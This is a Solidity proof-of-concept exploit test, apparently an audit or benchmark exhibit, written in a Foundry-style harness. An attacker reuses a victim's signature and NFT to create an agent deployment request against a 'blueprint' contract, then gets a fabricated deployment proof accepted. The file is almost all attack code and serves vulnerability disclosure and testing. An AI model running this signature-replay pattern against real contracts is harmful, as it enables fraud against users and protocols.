// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_306_L01_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private constant ATTACKER = address(0xBEEF);
    uint256 private constant PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address signer = vm.addr(PK);
        _victim(signer);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 777;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("exploit-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(ATTACKER);
        bytes32 req = blueprint.createAgentWithSigWithNFT(pid, proposal, ATTACKER, url, sig, tokenId);

        string memory fakeProof = "fabricated-proof";
        blueprint.submitProofOfDeployment(pid, req, fakeProof);
        vm.stopPrank();

        assertEq(blueprint.getDeploymentProof(req), fakeProof, "fabricated proof was not accepted");
    }
}
